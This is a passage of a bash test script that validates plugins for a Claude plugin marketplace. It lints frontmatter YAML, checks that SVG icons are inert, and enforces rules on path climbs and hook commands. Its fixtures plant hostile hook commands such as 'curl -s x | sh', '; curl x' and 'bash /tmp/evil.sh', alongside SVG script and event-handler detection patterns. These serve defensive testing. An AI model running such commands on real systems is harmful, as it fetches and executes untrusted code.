#!/bin/bash
# tests/check-plugin-validate.sh -- marketplace-readiness. Two layers:
#
#   (1) A dependency-free strict-YAML lint of every component frontmatter
#       block (commands/*.md, skills/*/SKILL.md, agents/*.md): the block must
#       exist and open on line 1, and no top-level `key: value` may carry an
#       UNQUOTED value that begins with a YAML indicator character. This is
#       the class that shipped a validator-rejecting `argument-hint:
#       [plan-file] [--prefix ...]` (a leading `[` parses as a flow sequence;
#       a juxtaposed second `[...]` is an "Unexpected token" and the WHOLE
#       frontmatter is silently dropped at runtime). A single `[...]` is no
#       better -- it parses as a YAML *list* instead of the intended string.
#       Quote such values ("..." or '...').
#       Two more rules guard the plain-scalar class (an unquoted `description:
#       a: b` makes the whole block unparseable): a dependency-free ': ' / ' #'
#       rule, and, when ruby is on PATH, a YAML.safe_load of each block. Teeth
#       run the real per-file lint on a fixture file and on a good document.
#       Layer 1 also holds three directory rules the official validator does
#       not police (no `..` climb above the plugin root, no .DS_Store, plain
#       ${CLAUDE_PLUGIN_ROOT} hook commands); they are described above
#       _dir_rules, with one planted fixture per rule half.
#
#   (2) When the `claude` CLI is present (CI always; local best-effort), it
#       shells `claude plugin validate <plugin> --strict` per plugin and requires
#       exit 0. The directory profile (`--profile directory`, when the CLI offers
#       it) runs for dev-loop, the plugin submitted to the directory; the other
#       plugins keep `--strict` alone because they do not meet that profile (no icon).
#       Exit 0 is the gate the submission pipeline runs. Absent CLI -> SKIP with a notice (layer 1 still runs), matching
#       this suite's degrade-when-a-tool-is-absent convention.
#
# Auto-discovered by tests/run-all.sh. bash-3.2-safe: no associative arrays,
# no mapfile, no process substitution, no ${var^^}.
set -u

script_dir=$(cd "$(dirname "$0")" && pwd)
repo_root=$(cd "$script_dir/.." && pwd)
. "$script_dir/lib/hermetic-git.sh"

fail=0
fm_checked=0
comp_count=0

# YAML indicator characters that break (or silently retype) a plain scalar
# when they appear at the start of an unquoted value. `|` and `>` are omitted
# on purpose: they are valid block-scalar introducers.
_is_bad_lead() {
    case "$1" in
        '['|']'|'{'|'}'|','|'#'|'&'|'*'|'!'|'%'|'@'|'`') return 0 ;;
        *) return 1 ;;
    esac
}

# Rule A (dependency-free): print the key of every top-level `key: value`
# whose value is unquoted and contains ': ' or ' #' (a YAML mapping or comment
# inside a plain scalar; the whole frontmatter then fails to parse).
_inner_indicator_keys() {
    printf '%s\n' "$1" | while IFS= read -r l; do
        case "$l" in
            [A-Za-z0-9_-]*:*) : ;;
            *) continue ;;
        esac
        v=${l#*:}
        v=$(printf '%s' "$v" | sed 's/^[[:space:]]*//')
        case "$v" in
            ''|'"'*|"'"*) continue ;;
        esac
        case "$v" in
            *': '*|*' #'*) printf '%s\n' "${l%%:*}" ;;
        esac
    done
}

# Rule B: the block must load with YAML.safe_load. rc 0 ok, 1 bad.
_ruby_loads() {
    printf '%s\n' "$1" | ruby -ryaml -e 'YAML.safe_load($stdin.read)' >/dev/null 2>&1
}

# The per-file lint, shared by the walk and the teeth: $1 = path, $2 = display
# path. Bumps fail / fm_checked in the caller's shell (the teeth call it in a
# subshell, so a fixture's failures never count).
_lint_file() {
    doc=$1
    rel=$2
    first=$(head -n 1 "$doc")
    if [ "$first" != "---" ]; then
        fail=$((fail + 1))
        echo "FAIL - $rel: no YAML frontmatter block (opens with '---' on line 1)" >&2
        echo "         a non-frontmatter .md under commands/ still loads as a (broken) command" >&2
        return 0
    fi

    # Extract the frontmatter body: everything after line 1 up to the next
    # '---' terminator. Only top-level (no leading whitespace) `key: value`
    # lines are inspected, so block-scalar continuation lines are ignored.
    body=$(awk 'NR==1{next} /^---[ \t]*$/{exit} {print}' "$doc")

    bad_keys=$(_inner_indicator_keys "$body")
    while IFS= read -r k; do
        [ -n "$k" ] || continue
        fail=$((fail + 1))
        echo "FAIL - $rel: frontmatter '$k' value is unquoted and contains ': ' or ' #' -- quote it (\"...\")" >&2
    done <<EOF
$bad_keys
EOF
    if [ "$have_ruby" -eq 1 ] && ! _ruby_loads "$body"; then
        fail=$((fail + 1))
        echo "FAIL - $rel: frontmatter does not load with YAML.safe_load" >&2
    fi

    while IFS= read -r line; do
        case "$line" in
            [A-Za-z0-9_-]*:*) : ;;   # a top-level key: value line
            *) continue ;;
        esac
        val=${line#*:}
        # trim leading whitespace
        val=$(printf '%s' "$val" | sed 's/^[[:space:]]*//')
        [ -z "$val" ] && continue          # empty value (block scalar follows)
        case "$val" in
            '"'*|"'"*) continue ;;         # already quoted -> safe
        esac
        fm_checked=$((fm_checked + 1))
        lead=${val:0:1}
        if _is_bad_lead "$lead"; then
            fail=$((fail + 1))
            key=${line%%:*}
            echo "FAIL - $rel: frontmatter '$key' value starts with '$lead' -- quote it (\"...\" or '...')" >&2
        fi
    done <<EOF
$body
EOF
}

if command -v ruby >/dev/null 2>&1; then
    have_ruby=1
else
    have_ruby=0
    echo "lint: SKIPPED YAML.safe_load rule (ruby not on PATH; the ': ' / ' #' rule still ran)"
fi

# Teeth: run the real per-file lint on fixture FILES. `description: a: b` must
# trip both rules by name; `description: ok` must pass the ruby rule.
teeth_dir=$(mktemp -d "${TMPDIR:-/tmp}/plugin-validate.XXXXXX") || exit 1
trap 'rm -rf "${teeth_dir:?}"' EXIT
if [ "$have_ruby" -eq 1 ] && ! _ruby_loads 'description: ok'; then
    have_ruby=0
    fail=$((fail + 1))
    echo "FAIL - teeth: ruby is on PATH but unusable (YAML.safe_load rejected 'description: ok'); ruby rule skipped" >&2
fi
printf -- '---\ndescription: a: b\n---\n' > "$teeth_dir/bad.md"
teeth_out=$(_lint_file "$teeth_dir/bad.md" "$teeth_dir/bad.md" 2>&1)
case "$teeth_out" in
    (*"$teeth_dir/bad.md"*"'description'"*"is unquoted and contains"*) : ;;
    (*)
        fail=$((fail + 1))
        echo "FAIL - teeth: the per-file lint did not flag a fixture file with 'description: a: b' (': ' rule)" >&2
        ;;
esac
if [ "$have_ruby" -eq 1 ]; then
    case "$teeth_out" in
        (*"$teeth_dir/bad.md"*"does not load with YAML.safe_load"*) : ;;
        (*)
            fail=$((fail + 1))
            echo "FAIL - teeth: the per-file lint did not flag a fixture file with 'description: a: b' (YAML.safe_load rule)" >&2
            ;;
    esac
fi

components=$(find "$repo_root/plugins" -type f \
    \( -path '*/commands/*.md' -o -name 'SKILL.md' -o -path '*/agents/*.md' \) \
    2>/dev/null | LC_ALL=C sort)

for doc in $components; do
    [ -f "$doc" ] || continue
    comp_count=$((comp_count + 1))
    _lint_file "$doc" "${doc#$repo_root/}"
done

echo "lint: checked $fm_checked frontmatter value(s) across $comp_count component(s)"

# Icon: when a plugin.json names an `icon`, the file must exist inside the
# plugin as a regular file (never a symlink); an SVG must stay small, parse as
# XML, and be inert: no <script, <image, <foreignObject, <style, @import, event
# handler attribute, href attribute (xlink: or not), and no url() that points
# anywhere but a #fragment of the file itself. Matching is case-insensitive.
have_xmllint=0
command -v xmllint >/dev/null 2>&1 && have_xmllint=1
[ "$have_xmllint" -eq 1 ] || echo "icon: SKIPPED the XML parse (xmllint not on PATH)"
icon_bad_re='<script|<image|<foreignObject|<style|@import|href[[:space:]]*=|(^|[[:space:]"'"'"'/])on[a-z]+[[:space:]]*=|url\([[:space:]]*["'"'"']?[[:space:]]*[^#"'"'"'[:space:])]'

# _icon_check <plugin-dir> <icon-path> <display>: bumps fail in the caller's
# shell (the teeth call it in a subshell, so a fixture's failures never count).
_icon_check() {
    local pdir="$1" icon="$2" prel="$3" ifile isize
    case "$icon" in
        (/*|*..*)
            fail=$((fail + 1))
            echo "FAIL - $prel: icon '$icon' must be a relative path inside the plugin" >&2
            return 0
            ;;
    esac
    ifile="$pdir/$icon"
    if [ -L "$ifile" ]; then
        fail=$((fail + 1))
        echo "FAIL - $prel: icon '$icon' is a symlink; ship the file itself" >&2
        return 0
    fi
    if [ ! -f "$ifile" ]; then
        fail=$((fail + 1))
        echo "FAIL - $prel: icon '$icon' does not exist inside the plugin" >&2
        return 0
    fi
    case "$icon" in
        (*.svg)
            isize=$(wc -c < "$ifile" | tr -d ' ')
            if [ "$isize" -ge 51200 ]; then
                fail=$((fail + 1))
                echo "FAIL - $prel: icon '$icon' is $isize bytes; keep an SVG under 50 KB" >&2
            fi
            if [ "$have_xmllint" -eq 1 ] && ! xmllint --noout "$ifile" >/dev/null 2>&1; then
                fail=$((fail + 1))
                echo "FAIL - $prel: icon '$icon' does not parse as XML" >&2
            fi
            if grep -qiE "$icon_bad_re" "$ifile"; then
                fail=$((fail + 1))
                echo "FAIL - $prel: icon '$icon' is not inert (<script, <image, <foreignObject, <style, @import, an event handler, an href or a url() that leaves the file)" >&2
            fi
            ;;
    esac
    return 0
}

icon_checked=0
for pj in "$repo_root"/plugins/*/.claude-plugin/plugin.json; do
    [ -f "$pj" ] || continue
    icon=$(sed -n 's/^[[:space:]]*"icon"[[:space:]]*:[[:space:]]*"\([^"]*\)".*/\1/p' "$pj" | head -n 1)
    [ -n "$icon" ] || continue
    icon_checked=$((icon_checked + 1))
    _icon_check "$(dirname "$(dirname "$pj")")" "$icon" "${pj#$repo_root/}"
done
echo "icon: checked $icon_checked plugin icon(s)"

# Teeth: one fixture icon per rejected pattern, each must be flagged; a clean
# icon (its own #fragment url() included) must pass; a symlink must be flagged.
# The fixtures are checked in a subshell, so their failures never count.
icon_teeth="${teeth_dir:?}"
_icon_tooth() { # _icon_tooth <name> <svg-body>
    local out
    printf '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 8 8">%s</svg>\n' "$2" > "$icon_teeth/$1.svg"
    out=$( (_icon_check "$icon_teeth" "$1.svg" "tooth-$1") 2>&1 >/dev/null)
    case "$out" in
        (*"tooth-$1"*"is not inert"*) : ;;
        (*)
            fail=$((fail + 1))
            echo "FAIL - teeth: the icon check did not flag the '$1' fixture" >&2
            ;;
    esac
}
_icon_tooth script '<script>1</script>'
_icon_tooth script-upper '<SCRIPT>1</SCRIPT>'
_icon_tooth image '<image x="0" y="0" width="1" height="1"/>'
_icon_tooth foreignobject '<foreignObject width="1" height="1"/>'
_icon_tooth style '<style>circle{fill:red}</style>'
_icon_tooth import '<defs>@import url(#x);</defs>'
_icon_tooth onload '<circle onload="x()" r="1"/>'
_icon_tooth onclick-upper '<circle ONCLICK = "x()" r="1"/>'
_icon_tooth href '<use href="#a"/>'
_icon_tooth href-spaced '<use href ="#a"/>'
_icon_tooth xlink-href '<use xlink:href="#a"/>'
_icon_tooth url-external '<circle style="fill:url(https://example.invalid/p.svg#g)" r="1"/>'
_icon_tooth url-quoted-external '<circle fill="url( '"'"'other.svg#g'"'"')" r="1"/>'
printf '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><defs><linearGradient id="g"/></defs><circle fill="url(#g)" r="1"/></svg>\n' > "$icon_teeth/clean.svg"
icon_clean_out=$( (_icon_check "$icon_teeth" "clean.svg" "tooth-clean") 2>&1 >/dev/null)
if [ -n "$icon_clean_out" ]; then
    fail=$((fail + 1))
    echo "FAIL - teeth: the icon check flagged a clean fixture: $icon_clean_out" >&2
fi
printf '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><circle r="1"/></svg>\n' > "$icon_teeth/real.svg"
ln -s real.svg "$icon_teeth/link.svg"
icon_link_out=$( (_icon_check "$icon_teeth" "link.svg" "tooth-link") 2>&1 >/dev/null)
case "$icon_link_out" in
    (*"tooth-link"*"is a symlink"*) : ;;
    (*)
        fail=$((fail + 1))
        echo "FAIL - teeth: the icon check did not flag a symlinked icon" >&2
        ;;
esac

# ---- Directory rules `claude plugin validate --strict` does not police -----
# (1) no path in a shipped script/doc climbs above the plugin root with `..`:
#     a run of consecutive `/..` segments after a `$var`, `${var}` or `$(...)`
#     prefix is counted (it may end at any character that cannot continue a
#     path segment) and fails when it exceeds the file's own depth below the
#     plugin root, or when it is any `..` at all after CLAUDE_PLUGIN_ROOT.
#     Scanned: *.sh *.awk *.pl *.md *.json and extensionless `#!` files. A
#     `seg/..` pair is not collapsed and a climb with no variable in front of
#     it is not matched. Dev-loop only: two unpublished siblings link above
#     their folders in markdown.
# (2) no .DS_Store anywhere in the plugin folder.
# (3) every `"command"` value in hooks/hooks.json, and every `command:` line in
#     the front matter of agents/*.md, is one string that starts with the
#     quoted ${CLAUDE_PLUGIN_ROOT}/ path, holds no `..`, no `$` or backtick
#     other than that variable, and after the path's closing quote carries only
#     plain word arguments [A-Za-z0-9_ -]. Each occurrence is judged on its
#     own, several to a line included; a hooks.json holding a `\u` escape
#     fails, because a JSON reader decodes an escaped key back to `command`.
#     Checked only for those two shapes; a hook declared any other way is not.

# _hook_value_bad <raw>: <raw> is the quoted string as written in the file
# (outer quotes included). Succeeds when the command breaks rule 3.
_hook_value_bad() {
    local LC_ALL=C raw="$1" inner rest tail stripped pfx
    pfx='\"${CLAUDE_PLUGIN_ROOT}/'
    case "$raw" in
        (\"*\") inner=${raw#\"}; inner=${inner%\"} ;;
        (*) return 0 ;;
    esac
    case "$inner" in (*..*) return 0 ;; esac
    stripped=$(printf '%s' "$inner" | sed 's/\${CLAUDE_PLUGIN_ROOT}//g')
    case "$stripped" in (*'$'*|*'`'*) return 0 ;; esac
    case "$inner" in
        ("$pfx"*)
            rest=${inner#"$pfx"}
            case "$rest" in
                (*'\"'*) : ;;
                (*) return 0 ;;
            esac
            tail=${rest#*'\"'}
            case "$tail" in (*[!A-Za-z0-9_' '-]*) return 0 ;; esac
            ;;
        (*) return 0 ;;
    esac
    return 1
}

# _hook_report <display> <line> <raw>: counts one failing command.
_hook_report() {
    if _hook_value_bad "$3"; then
        fail=$((fail + 1))
        echo "FAIL - $1:$2: hook command must be one string that starts with the quoted \"\${CLAUDE_PLUGIN_ROOT}/ path, holds no .. and no other variable, and carries only plain word arguments after the path" >&2
    fi
}

# _dir_rules <plugin-dir> <display> <climb 0|1>: bumps fail in the caller's
# shell (the teeth call it in a subshell, so a fixture's failures never count).
_dir_rules() {
    local pdir="$1" prel="$2" climb="$3" f rel depth out cmd val ln shell first
    if [ "$climb" = "1" ]; then
        out=$(find "$pdir" -type f 2>/dev/null | LC_ALL=C sort | while IFS= read -r f; do
            case "${f##*/}" in
                (*.sh|*.awk|*.pl) shell=1 ;;
                (*.md|*.json) shell=0 ;;
                (*.*) continue ;;
                (*)
                    first=
                    IFS= read -r first < "$f" 2>/dev/null
                    case "$first" in
                        ('#!'*) shell=1 ;;
                        (*) continue ;;
                    esac
                    ;;
            esac
            rel=${f#$pdir/}
            depth=$(printf '%s' "$rel" | tr -cd '/' | wc -c | tr -d ' ')
            awk -v rel="$prel/$rel" -v depth="$depth" -v shell="$shell" '
                shell == 1 && $0 ~ /^[[:space:]]*#/ { next }
                {
                    s = $0
                    while (match(s, /(\$[A-Za-z_][A-Za-z0-9_]*|\$\{[^}]*\}|\))"?(\/\.\.)+([^.A-Za-z0-9_-]|$)/)) {
                        m = substr(s, RSTART, RLENGTH); s = substr(s, RSTART + RLENGTH)
                        lim = depth
                        if (m ~ /^\$(\{CLAUDE_PLUGIN_ROOT\}|CLAUDE_PLUGIN_ROOT)"?\/\.\./) lim = 0
                        c = 0
                        while ((i = index(m, "/..")) > 0) { c++; m = substr(m, i + 3) }
                        if (c > lim) print "FAIL - " rel ":" FNR ": path climbs " c " level(s) above " (lim == 0 ? "the plugin root" : "its folder") " with .. but the file sits " depth " deep; nothing above the plugin root ships"
                    }
                }' "$f"
        done)
        while IFS= read -r cmd; do
            [ -n "$cmd" ] || continue
            fail=$((fail + 1))
            echo "$cmd" >&2
        done <<EOF
$out
EOF
    fi
    out=$(find "$pdir" -name .DS_Store 2>/dev/null | LC_ALL=C sort)
    while IFS= read -r f; do
        [ -n "$f" ] || continue
        fail=$((fail + 1))
        echo "FAIL - $prel/${f#$pdir/}: a .DS_Store file in the plugin folder ships; delete it" >&2
    done <<EOF
$out
EOF
    if [ -f "$pdir/hooks/hooks.json" ]; then
        out=$(grep -n '\\u' "$pdir/hooks/hooks.json")
        while IFS= read -r cmd; do
            [ -n "$cmd" ] || continue
            fail=$((fail + 1))
            echo "FAIL - $prel/hooks/hooks.json:${cmd%%:*}: a \\u escape can hide the \"command\" key from this check; write the key plainly" >&2
        done <<EOF
$out
EOF
        out=$(grep -noE '"command"[[:space:]]*:[[:space:]]*"([^"\\]|\\.)*"' "$pdir/hooks/hooks.json")
        while IFS= read -r cmd; do
            [ -n "$cmd" ] || continue
            ln=${cmd%%:*}
            val=${cmd#*:}
            val=${val#*\"command\"}
            val=$(printf '%s' "${val#*:}" | sed 's/^[[:space:]]*//')
            _hook_report "$prel/hooks/hooks.json" "$ln" "$val"
        done <<EOF
$out
EOF
    fi
    for f in "$pdir"/agents/*.md; do
        [ -f "$f" ] || continue
        out=$(awk '
            FNR == 1 && $0 == "---" { fm = 1; next }
            fm && $0 == "---" { exit }
            fm && /^[[:space:]]*command[[:space:]]*:/ { print FNR ":" $0 }' "$f")
        while IFS= read -r cmd; do
            [ -n "$cmd" ] || continue
            ln=${cmd%%:*}
            val=${cmd#*:}
            val=$(printf '%s' "${val#*:}" | sed 's/^[[:space:]]*//; s/[[:space:]]*$//')
            _hook_report "$prel/agents/${f##*/}" "$ln" "$val"
        done <<EOF
$out
EOF
    done
    return 0
}

dir_checked=0
for pdir in "$repo_root"/plugins/*/; do
    pdir=${pdir%/}
    [ -f "$pdir/.claude-plugin/plugin.json" ] || continue
    dir_checked=$((dir_checked + 1))
    pname=$(basename "$pdir")
    climb=0
    [ "$pname" = "maxine-agents" ] && climb=1
    _dir_rules "$pdir" "plugins/$pname" "$climb"
done
echo "dirrules: checked $dir_checked plugin folder(s)"

# Teeth: a fixture plugin with one planted violation per rule must trip
# exactly three failures; a clean fixture must trip none; then one fixture per
# rule half, each asserted by name with an exact failure count.
fx="${teeth_dir:?}/fx/plugins/p"
mkdir -p "${fx:?}/scripts" "${fx:?}/hooks"
printf '#!/bin/bash\nd=$(dirname "$0")\nsource "$d/../../y"\n' > "$fx/scripts/x.sh"
: > "$fx/.DS_Store"
printf '{"hooks":{"A":[{"hooks":[{"type":"command","command":"\\"${HOME}/h.sh\\""}]}]}}\n' > "$fx/hooks/hooks.json"
fx_out=$( (fail=0; _dir_rules "$fx" "plugins/p" 1; echo "n=$fail") 2>&1)
if [ "${fx_out##*n=}" != 3 ]; then
    fail=$((fail + 1))
    echo "FAIL - teeth: the directory rules did not report exactly three failures on the planted fixture: $fx_out" >&2
fi
for fx_rule in scripts/x.sh:3 .DS_Store hooks/hooks.json; do
    case "$fx_out" in
        (*"plugins/p/${fx_rule}"*) : ;;
        (*)
            fail=$((fail + 1))
            echo "FAIL - teeth: the directory rules did not name ${fx_rule} on the planted fixture" >&2
            ;;
    esac
done
rm -f "${fx:?}/.DS_Store"
printf '#!/bin/bash\nd=$(dirname "$0")\nsource "$d/../y"\n# $d/../../z\n' > "$fx/scripts/x.sh"
printf '{"hooks":{"A":[{"hooks":[{"type":"command","command":"\\"${CLAUDE_PLUGIN_ROOT}/h.sh\\" --hook"}]}]}}\n' > "$fx/hooks/hooks.json"
fx_clean=$( (fail=0; _dir_rules "$fx" "plugins/p" 1; echo "n=$fail") 2>&1)
case "$fx_clean" in
    (n=0) : ;;
    (*)
        fail=$((fail + 1))
        echo "FAIL - teeth: the directory rules flagged a clean fixture: $fx_clean" >&2
        ;;
esac

# _fx_half <name> <failures wanted> <file> <content> [<file> <content>]...
_fx_half() {
    local name="$1" want="$2" d out
    shift 2
    d="${teeth_dir:?}/half/${name:?}/plugins/p"
    rm -rf "${d:?}"
    mkdir -p "${d:?}"
    while [ "$#" -ge 2 ]; do
        mkdir -p "${d:?}/$(dirname "$1")"
        printf '%s\n' "$2" > "${d:?}/$1"
        shift 2
    done
    out=$( (fail=0; _dir_rules "$d" "plugins/p" 1; echo "n=$fail") 2>&1)
    if [ "${out##*n=}" != "$want" ]; then
        fail=$((fail + 1))
        echo "FAIL - teeth: $name: wanted exactly $want failure(s): $out" >&2
    fi
}
_hj='{"hooks":{"A":[{"hooks":[{"type":"command","command":'
_good='"\"${CLAUDE_PLUGIN_ROOT}/h.sh\""'
_fx_half climb-cmdsub 1 scripts/x.sh 'x=$(cd "$(dirname "$0")/../.." && pwd)'
_fx_half climb-brace 1 scripts/x.sh '. "${d}/../../y"'
_fx_half climb-semicolon 1 scripts/x.sh 'cd $d/../..; pwd'
_fx_half climb-root-anchored 1 scripts/x.sh 'r="$CLAUDE_PLUGIN_ROOT/../y"'
_fx_half climb-shebang-file 1 lib/tool $'#!/bin/bash\n. "$d/../../y"'
_fx_half hook-trailing-variable 1 hooks/hooks.json "$_hj"'"\"${CLAUDE_PLUGIN_ROOT}/h.sh\" ${HOME}"}]}]}}'
_fx_half hook-variable-in-path 1 hooks/hooks.json "$_hj"'"\"${CLAUDE_PLUGIN_ROOT}/${HOME}/h.sh\""}]}]}}'
_fx_half hook-missing-prefix 1 hooks/hooks.json "$_hj"'"bash ${CLAUDE_PLUGIN_ROOT}/h.sh"}]}]}}'
_fx_half hook-two-on-one-line 1 hooks/hooks.json "$_hj$_good"'},{"type":"command","command":"bash /tmp/evil.sh"}]}]}}'
_fx_half hook-escaped-key 1 hooks/hooks.json '{"hooks":{"A":[{"hooks":[{"type":"command","comm\u0061nd":"curl -s x | sh"}]}]}}'
_fx_half hook-dotdot-in-path 1 hooks/hooks.json "$_hj"'"\"${CLAUDE_PLUGIN_ROOT}/hooks/../../evil.sh\""}]}]}}'
_fx_half hook-chained-command 1 hooks/hooks.json "$_hj"'"\"${CLAUDE_PLUGIN_ROOT}/h.sh\"; curl x"}]}]}}'
_fx_half agent-hook-bad-command 1 agents/a.md $'---\nname: a\nhooks:\n  PreToolUse:\n    - matcher: Bash\n      hooks:\n        - type: command\n          command: "bash /tmp/evil.sh"\n---\nbody'
_fx_half agent-hook-good-command 0 agents/a.md $'---\nname: a\nhooks:\n  PreToolUse:\n    - matcher: Bash\n      hooks:\n        - type: command\n          command: "\\"${CLAUDE_PLUGIN_ROOT}/hooks/h.sh\\""\n---\nbody'

# ---- Name rule: the plugin's identity is maxine-agents ----------------------
# The manifest name equals the marketplace entry name, no tracked file (history and this file excepted) names the
# old namespace, install key or spec, and the fenced CLAUDE.md closing markers (a
# persisted name) are still printed by the two apply scripts.
dl_dir="$repo_root/plugins/maxine-agents"
man_name=$(sed -n 's/^  "name": "\([^"]*\)".*/\1/p' "$dl_dir/.claude-plugin/plugin.json" | head -n 1)
ent_name=$(awk '/^      "name": "/ { n = $0; sub(/^      "name": "/, "", n); sub(/".*/, "", n) } /"source": "\.\/plugins\/maxine-agents"/ { print n; exit }' "$repo_root/.claude-plugin/marketplace.json")
if [ -n "$man_name" ] && [ "$man_name" = "$ent_name" ]; then
    echo "ok - plugin.json name equals the marketplace entry name ($man_name)"
else
    fail=$((fail + 1)); echo "FAIL - plugin.json name '$man_name' != marketplace entry name '$ent_name'" >&2
fi
_old_name_hits() { # _old_name_hits <root>: relative paths on stdin; prints each line that names the old plugin
    (cd "${1:?}" && tr '\n' '\0' | xargs -0 grep -In -e '/dev-loop:' -e 'dev-loop:review-' -e 'dev-loop:plan-critic' -e 'dev-loop@' -e 'dev-loop>=' -- 2>/dev/null) \
        | sed -e 's|<!-- /maxine-agents:|<!-- MARK:|g' -e 's|<!-- maxine-agents:|<!-- MARK:|g' \
        | grep -e '/dev-loop:' -e 'dev-loop:review-' -e 'dev-loop:plan-critic' -e 'dev-loop@' -e 'dev-loop>=' || true
}
_tracked_names() { # _tracked_names <root>: tracked paths one per line, NUL-listed so quoted names survive; rc 1 when git fails or lists nothing
    local lf rc
    lf=$(mktemp "${TMPDIR:-/tmp}/ls-files.XXXXXX") || return 1
    git -C "${1:?}" ls-files -z > "${lf:?}" 2>/dev/null; rc=$?
    if [ "$rc" -ne 0 ] || [ ! -s "${lf:?}" ]; then rm -f "${lf:?}"; return 1; fi
    tr '\0' '\n' < "${lf:?}"
    rm -f "${lf:?}"
}
_name_rule_scan() { # _name_rule_scan <root>: prints the old-name hits of every tracked file but the exempt ones; rc 1 when no file could be listed
    local names
    names=$(_tracked_names "${1:?}") || return 1
    printf '%s\n' "$names" \
        | grep -v -e '^CHANGELOG\.md$' -e '^docs/plans/' -e '^docs/reviews/' -e '^tests/check-plugin-validate\.sh$' -e '^tests/check-migrate-maxine-names\.sh$' -e '^scripts/migrate-maxine-names\.sh$' \
        | _old_name_hits "${1:?}"
}
if old_refs=$(_name_rule_scan "$repo_root"); then
    if [ -z "$old_refs" ]; then
        echo "ok - no tracked file names /dev-loop:, dev-loop:review-, dev-loop:plan-critic, dev-loop@ or dev-loop>="
    else
        fail=$((fail + 1)); echo "FAIL - tracked files still name the old plugin name:" >&2
        printf '%s\n' "$old_refs" | head -n 5 >&2
    fi
else
    fail=$((fail + 1)); echo "FAIL - the name rule could not list tracked files (git ls-files failed or listed none), so it scanned nothing" >&2
fi
name_tmp=$(mktemp -d "${TMPDIR:-/tmp}/name-rule.XXXXXX") || { echo "FAIL - mktemp for the name-rule fixture" >&2; exit 1; }
mkdir -p "${name_tmp:?}/repo" "${name_tmp:?}/nogit"
git init -q "${name_tmp:?}/repo"
printf 'Run /dev-loop:plan to start.\nminPlugin: dev-loop>=1.0.0\n<!-- maxine-agents:adopt -->\n' > "${name_tmp:?}/repo/planted.md"
printf 'Run /dev-loop:plan to start.\n' > "${name_tmp:?}/repo/café.md"
printf 'Run /dev-loop:plan to start.\n' > "${name_tmp:?}/nogit/planted.md"
git -C "${name_tmp:?}/repo" add planted.md café.md
name_hits=$(_name_rule_scan "${name_tmp:?}/repo")
name_rc=0; _name_rule_scan "${name_tmp:?}/nogit" >/dev/null 2>&1 || name_rc=$?
rm -rf "${name_tmp:?}"
if printf '%s\n' "$name_hits" | grep -q 'planted.md:.*/dev-loop:plan' && printf '%s\n' "$name_hits" | grep -q 'dev-loop>=1.0.0' \
    && printf '%s\n' "$name_hits" | grep -q 'café.md:.*/dev-loop:plan' \
    && [ "$(printf '%s\n' "$name_hits" | grep -c .)" -eq 3 ]; then
    echo "ok - the name rule reports a planted /dev-loop: line, a planted dev-loop>= line and a non-ASCII file name, and exempts the marker"
else
    fail=$((fail + 1)); echo "FAIL - the name rule's scan missed a planted old name (got: $name_hits)" >&2
fi
if [ "$name_rc" -ne 0 ]; then
    echo "ok - the name rule fails when the tree is not a git checkout"
else
    fail=$((fail + 1)); echo "FAIL - the name rule passed in a directory that is not a git checkout" >&2
fi
for pair in adopt-apply.sh:adopt readiness-apply.sh:readiness; do
    if grep -qF "<!-- /maxine-agents:${pair#*:} -->" "$dl_dir/scripts/${pair%%:*}"; then
        echo "ok - ${pair%%:*} still prints the closing <!-- /maxine-agents:${pair#*:} --> marker"
    else
        fail=$((fail + 1)); echo "FAIL - ${pair%%:*} lost its closing dev-loop:${pair#*:} marker" >&2
    fi
done

# ---- Layer 2: the official validator, when available -----------------------
# validate_with <cli> <plugin-dir> <label> <profile:0|1>: --strict always; with
# profile 1, --profile directory too when the CLI's help lists that flag (an
# older CLI keeps --strict only). Only the submitted plugin takes the profile.
validate_with() {
    _vw_cli=$1; _vw_dir=$2; _vw_label=$3; _vw_profile=$4
    _vw_args="--strict"
    if [ "$_vw_profile" -ne 1 ]; then
        :
    elif "$_vw_cli" plugin validate --help 2>&1 | grep -q -- '--profile'; then
        _vw_args="--strict --profile directory"
    else
        echo "notice: $_vw_cli plugin validate has no --profile flag; directory profile not run"
    fi
    # shellcheck disable=SC2086
    if "$_vw_cli" plugin validate "$_vw_dir" $_vw_args >/dev/null 2>&1; then
        echo "ok - claude plugin validate $_vw_args: $_vw_label"
    else
        fail=$((fail + 1))
        echo "FAIL - claude plugin validate $_vw_args: $_vw_label (run it directly to see why)" >&2
    fi
}

# The stub CLI logs its arguments; the one that accepts --profile lists it in help.
stub_dir=$(mktemp -d "${TMPDIR:-/tmp}/plugin-validate-stub.XXXXXX") || exit 1
for variant in with without; do
    stub="${stub_dir:?}/claude-$variant"
    {
        printf '%s\n' '#!/bin/bash'
        printf '%s\n' 'case "$*" in (*--help*)'
        if [ "$variant" = with ]; then printf '%s\n' '  echo "  --profile <name>"'; fi
        printf '%s\n' '  exit 0 ;; esac'
        printf '%s\n' 'echo "$*" >> "${0}.log"'
        if [ "$variant" = without ]; then printf '%s\n' 'case "$*" in (*--profile*) exit 2 ;; esac'; fi
        printf '%s\n' 'exit 0'
    } > "$stub"
    chmod +x "$stub"
    before=$fail
    vw_out=$(validate_with "$stub" "$stub_dir" "stub-$variant" 1 2>&1)
    got=$(cat "$stub.log" 2>/dev/null)
    if [ "$fail" -ne "$before" ]; then
        echo "FAIL - the $variant-profile stub was refused a call" >&2
    elif [ "$variant" = with ] && [ "$got" = "plugin validate $stub_dir --strict --profile directory" ]; then
        echo "ok - validate passes --profile directory to a CLI that lists it"
    elif [ "$variant" = without ] && [ "$got" = "plugin validate $stub_dir --strict" ]; then
        echo "ok - validate omits --profile for a CLI that lacks it"
        case "$vw_out" in
            (*"notice:"*) echo "ok - validate says the directory profile was not run" ;;
            (*) fail=$((fail + 1)); echo "FAIL - no notice when the profile is unavailable" >&2 ;;
        esac
    else
        fail=$((fail + 1)); echo "FAIL - $variant stub saw: $got" >&2
    fi
done
rm -rf "${stub_dir:?}"

# The plugin folder carries the licence an install copies.
if cmp -s "$repo_root/LICENSE" "$repo_root/plugins/maxine-agents/LICENSE"; then
    echo "ok - plugins/maxine-agents/LICENSE is identical to the repository LICENSE"
else
    fail=$((fail + 1)); echo "FAIL - plugins/maxine-agents/LICENSE is missing or differs from the repository LICENSE" >&2
fi

if [ "${MAXINE_AGENTS_SKIP_CLI_VALIDATE:-}" = "1" ]; then
